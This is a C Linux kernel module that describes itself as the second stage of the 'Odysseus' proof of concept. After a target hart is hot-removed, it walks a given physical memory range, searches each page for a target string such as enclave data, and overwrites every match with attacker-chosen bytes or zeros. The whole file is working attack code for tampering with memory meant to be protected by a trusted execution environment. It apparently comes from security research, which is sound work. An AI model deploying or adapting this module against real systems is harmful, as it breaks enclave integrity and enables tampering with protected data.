/*
 * modify_data.c - search for and replace a string in physical memory.
 *
 * Second stage of the Odysseus PoC: once the target hart has been hot-removed,
 * scan a physical memory range from within the Linux kernel and overwrite a
 * target string (e.g. enclave data) with attacker-controlled content.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/mm.h>
#include <linux/io.h>
#include <linux/errno.h>
#include <linux/page-flags.h>
#include <linux/highmem.h>
#include <linux/sched.h>
#include <linux/cpumask.h>
#include <linux/smp.h>
#include <linux/minmax.h>   /* min/max helpers. */
#include <linux/string.h>   /* memcmp/memcpy/memset/strlen. */

static unsigned long phys_addr = 0;      /* Start physical address. */
static unsigned int target_cpu = 0;      /* CPU core to run on (0-based). */
static unsigned long mem_size = 0;       /* Size of contiguous memory to scan (bytes). */
static char *target_string = NULL;       /* String to search for. */
static char *new_string = NULL;          /* Replacement string. */

module_param(phys_addr, ulong, 0644);
module_param(target_cpu, uint, 0644);
module_param(mem_size, ulong, 0644);
module_param(target_string, charp, 0644);
module_param(new_string, charp, 0644);

MODULE_PARM_DESC(phys_addr, "Start physical address (hex) to access");
MODULE_PARM_DESC(target_cpu, "Target CPU core (0-based) to run on");
MODULE_PARM_DESC(mem_size, "Size of continuous physical memory to access (bytes)");
MODULE_PARM_DESC(target_string, "Target string to search in physical memory");
MODULE_PARM_DESC(new_string, "New string to replace target string (NULL = fill 0)");

static int __init phys_mem_replace_init(void)
{
    struct task_struct *curr;
    cpumask_t orig_mask, target_mask;
    int ret;
    phys_addr_t end_phys;               /* End of the scanned range (inclusive). */
    unsigned long start_pfn, end_pfn;   /* First/last page frame in the range. */
    size_t target_len, new_len;         /* Length of target/replacement strings. */
    unsigned int search_count = 0;      /* Matches found. */
    unsigned int replace_count = 0;     /* Matches overwritten. */

    /* Validate module parameters. */
    if (phys_addr == 0) {
        printk(KERN_ERR "phys_addr must be non-zero!\n");
        return -EINVAL;
    }

    if (mem_size == 0) {
        printk(KERN_ERR "mem_size must be greater than 0!\n");
        return -EINVAL;
    }

    if (!target_string || strlen(target_string) == 0) {
        printk(KERN_ERR "target_string must be non-empty!\n");
        return -EINVAL;
    }

    if (target_cpu >= num_online_cpus()) {
        printk(KERN_ERR "Invalid target CPU %u (online CPUs: %u)\n",
               target_cpu, num_online_cpus());
        return -EINVAL;
    }

    /* Compute the inclusive end address, guarding against overflow. */
    end_phys = phys_addr + mem_size - 1;
    if (end_phys < phys_addr) {
        printk(KERN_ERR "mem_size too large, physical address overflow!\n");
        return -EINVAL;
    }

    target_len = strlen(target_string);
    new_len = new_string ? strlen(new_string) : 0;

    printk(KERN_INFO "=====================================\n");
    printk(KERN_INFO "Physical Memory Search & Replace Start\n");
    printk(KERN_INFO "Start physical addr: 0x%lx\n", phys_addr);
    printk(KERN_INFO "End physical addr:   0x%llx\n", (unsigned long long)end_phys);
    printk(KERN_INFO "Memory size:         %lu bytes\n", mem_size);
    printk(KERN_INFO "Target string:       '%s' (length: %zu)\n", target_string, target_len);
    printk(KERN_INFO "New string:          '%s' (length: %zu)\n",
           new_string ? new_string : "NULL", new_len);
    printk(KERN_INFO "Target CPU:          %u\n", target_cpu);
    printk(KERN_INFO "=====================================\n");

    /* Pin the current task to the target CPU. */
    curr = current;
    cpumask_copy(&orig_mask, curr->cpus_ptr);
    cpumask_clear(&target_mask);
    cpumask_set_cpu(target_cpu, &target_mask);

    ret = set_cpus_allowed_ptr(curr, &target_mask);
    if (ret) {
        printk(KERN_ERR "Failed to bind to CPU %u (err: %d)\n", target_cpu, ret);
        return ret;
    }

    /* Confirm which CPU we are now running on. */
    printk(KERN_INFO "Running on CPU: %d (expected: %d)\n\n",
           smp_processor_id(), target_cpu);

    /* Compute the page-frame range to scan. */
    start_pfn = phys_addr >> PAGE_SHIFT;
    end_pfn = end_phys >> PAGE_SHIFT;

    /* Walk every page in the range. */
    for (unsigned long pfn = start_pfn; pfn <= end_pfn; pfn++) {
        struct page *page;
        void *virt_addr;
        u8 *page_ptr;
        phys_addr_t page_phys = (phys_addr_t)pfn << PAGE_SHIFT;
        phys_addr_t page_start = page_phys;
        phys_addr_t page_end = page_phys + PAGE_SIZE - 1;

        /* Start/end of the valid region within this page. */
        phys_addr_t range_start = max(page_start, (phys_addr_t)phys_addr);
        phys_addr_t range_end = min(page_end, end_phys);
        off_t page_off = range_start - page_start;        /* Valid-region offset. */
        size_t valid_len = range_end - range_start + 1;   /* Valid-region length. */

        pr_debug("---------------- PFN: %lu ----------------\n", pfn);
        pr_debug("Page phys range: 0x%llx - 0x%llx\n",
                 (unsigned long long)page_start, (unsigned long long)page_end);
        pr_debug("Valid range:     0x%llx - 0x%llx (offset: %lld, len: %zu)\n",
                 (unsigned long long)range_start, (unsigned long long)range_end,
                 (long long)page_off, valid_len);

        /* Skip pages without a valid struct page. */
        page = pfn_to_page(pfn);
        if (!page) {
            printk(KERN_ERR "PFN %lu: Invalid page!\n", pfn);
            continue;
        }

        /* Skip reserved/special pages to avoid crashing the kernel. */
        if (PageReserved(page) || PageSlab(page) || PageHuge(page)) {
            printk(KERN_WARNING "PFN %lu: Reserved/special page, skip!\n", pfn);
            continue;
        }

        /* Map the page into the kernel address space. */
        virt_addr = kmap_local_page(page);
        if (!virt_addr) {
            printk(KERN_ERR "PFN %lu: kmap_local_page failed!\n", pfn);
            continue;
        }
        page_ptr = (u8 *)virt_addr + page_off;

        /* Search the valid region for the target string. */
        if (valid_len < target_len) {
            pr_debug("PFN %lu: Valid len (%zu) < target len (%zu), skip search\n",
                     pfn, valid_len, target_len);
            kunmap_local(virt_addr);
            continue;
        }

        /* Try every possible starting offset. */
        for (off_t i = 0; i <= valid_len - target_len; i++) {
            if (memcmp(page_ptr + i, target_string, target_len) == 0) {
                search_count++;
                printk(KERN_INFO "PFN %lu: Found target string at offset %lld (phys: 0x%llx)\n",
                       pfn, (long long)(page_off + i),
                       (unsigned long long)(range_start + i));

                /* 1. Copy the replacement (bounded to the target length). */
                size_t copy_len = min(new_len, target_len);
                if (new_string && copy_len > 0) {
                    memcpy(page_ptr + i, new_string, copy_len);
                }

                /* 2. Zero-fill the remainder if the replacement is shorter. */
                if (target_len > new_len) {
                    memset(page_ptr + i + new_len, 0, target_len - new_len);
                }

                replace_count++;
                printk(KERN_INFO "PFN %lu: Replaced successfully (copy: %zu bytes, fill 0: %zu bytes)\n",
                       pfn, copy_len, (target_len > new_len) ? (target_len - new_len) : 0);
            }
        }

        /* Unmap the page. */
        kunmap_local(virt_addr);
    }

    /* Restore the original CPU affinity. */
    set_cpus_allowed_ptr(curr, &orig_mask);

    /* Log the summary. */
    printk(KERN_INFO "\n=====================================\n");
    printk(KERN_INFO "Search & Replace Summary\n");
    printk(KERN_INFO "Total found target string: %u times\n", search_count);
    printk(KERN_INFO "Total replaced successfully: %u times\n", replace_count);
    printk(KERN_INFO "CPU affinity restored\n");
    printk(KERN_INFO "=====================================\n");

    return 0;
}

static void __exit phys_mem_replace_exit(void)
{
    printk(KERN_INFO "Physical memory replace module unloaded\n");
}

module_init(phys_mem_replace_init);
module_exit(phys_mem_replace_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Search and replace string in specified continuous physical memory on target CPU");
